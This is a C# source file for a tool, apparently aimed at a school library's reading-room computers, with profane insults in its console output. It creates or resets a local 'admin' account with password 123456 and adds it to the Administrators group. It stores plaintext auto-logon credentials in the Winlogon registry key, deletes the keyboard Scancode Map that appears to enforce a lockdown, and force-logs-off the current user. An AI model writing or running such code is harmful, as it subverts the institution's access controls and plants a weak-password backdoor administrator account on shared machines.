using System;
using System.Diagnostics;
using System.Threading;
using Microsoft.Win32;

static class KillLogic
{
    static void Log(string msg) { Console.WriteLine(msg); }
    
    static int RunCmd(string f, string a)
    {
        try {
            var p = Process.Start(new ProcessStartInfo {
                FileName = f, Arguments = a,
                UseShellExecute = false, CreateNoWindow = true,
                RedirectStandardOutput = true, RedirectStandardError = true
            });
            p.WaitForExit(); return p.ExitCode;
        } catch { return -1; }
    } 

    public static void FirstClean()
    {
        try { Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
        Console.Title = "Fucker HFLibrary - By Zxi2233 & Harry20120330";
        Log("操你妈的华附阅览室"); Log(" ");
        Log("[OK] 已获得管理员权限"); Log(" ");

        // ========== 1. Admin 账户设置 ==========
        Log("========== Set Admin Account ==========");
        Log("[1/3] 检查admin账户是否存在...");
        if (RunCmd("net", "user admin") == 0) { 
            Log("[OK] 重置admin账户密码"); 
            RunCmd("net", "user admin 123456"); 
        }
        else { 
            Log("创建admin账户"); 
            RunCmd("net", "user admin 123456 /add"); 
        }
        
        Log("[2/3] 将admin添加为管理员...");
        RunCmd("net", "localgroup administrators admin /add");
        
        Log("[3/3] 设置admin账户永不过期...");
        RunCmd("net", "accounts /maxpwage:unlimited");
        Log(" ");

        // ========== 2. Admin 自动登录设置 ==========
        Log("========== Set Admin Account Auto Login ==========");
        Log("配置Windows自动登录为admin账户...");
        try {
            string kp = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
            using (var key = Registry.LocalMachine.OpenSubKey(kp, true)) {
                key.SetValue("AutoAdminLogon", "1", RegistryValueKind.String);
                key.SetValue("DefaultUserName", "admin", RegistryValueKind.String);
                key.SetValue("DefaultPassword", "123456", RegistryValueKind.String);
                key.SetValue("AutoLogonCount", 1, RegistryValueKind.DWord);
            }
        } catch {
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v AutoAdminLogon /t REG_SZ /d 1 /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultUserName /t REG_SZ /d admin /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultPassword /t REG_SZ /d 123456 /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v AutoLogonCount /t REG_DWORD /d 1 /f");
        }
        Log("[OK] 自动登录已启用"); Log(" ");

        // ========== 3. 清理键盘映射 ==========
        Log("========== Clean Keyboard Mapping ==========");
        Log("[1/1] 清理键盘映射注册表...");
        RunCmd("reg", "delete \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Keyboard Layout\" /v \"Scancode Map\" /f");
        Log(" ");

        // ========== 4. 倒计时注销并自动登录 ==========
        Log("========== Logout & Auto Login ==========");
        Log("admin 密码：123456");
        Log("操作完成！将在 3 秒后注销当前账户，并自动登录 admin...");
        Log(" ");
        
        // 3秒倒计时
        Thread.Sleep(3000);
        Log("正在强制注销...");
        // /l 表示注销，/f 表示强制关闭应用程序而不警告
        RunCmd("shutdown", "/l /f"); 
    }
}
